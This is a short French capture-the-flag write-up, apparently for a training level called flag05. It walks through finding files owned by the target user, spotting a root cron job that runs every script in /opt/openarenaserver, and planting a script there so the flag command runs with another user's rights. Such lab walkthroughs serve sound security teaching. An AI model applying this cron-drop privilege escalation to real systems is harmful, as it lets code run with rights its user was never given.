On essaie de trouver comment se connecter a flag05 :

```bash
find / -user flag05 2>/dev/null
```

--> Cela nous donne :
```bash
/rofs/usr/sbin/openarenaserver
/usr/sbin/openarenaserver
```

Ces deux fichiers ont ete cree par flag05.

```bash
cat /usr/sbin/openarenaserver
```
--> On obtient un code qui lit et execute les fichiers dans **/opt/openarenaserver** (avant de supprimer le contenu)

On peut executer le file avec ``sh /opt/openarenaserver``, mais quand on fait cela, on utilise notre sh, et donc le getflag est vide. Il faut qu'il soit execute par quelqu'un d'autre.

```bash
service cron status
```

--> On a l'id 1285

```bash
ps -p 1285 -f
```
--> Un cron est instancie par root, et j'ai constate que mes fichiers disparaissaient avant meme de pouvoir faire **sh /usr/sbin/openarenaserver**.


J'en deduis que le cron appelle **/usr/sbin/openarenaserver** regulierement.
--> Je vais creer un file dans /opt/openarenaserver ayant pour contenu `getflag > /tmp/result`

```bash
echo "getflag > /tmp/result" > /opt/openarenaserver/getflag.sh
```

--> On attend que le script soit execute (pas long). Puis...

```bash
cat /tmp/result
```

--> On a notre flag.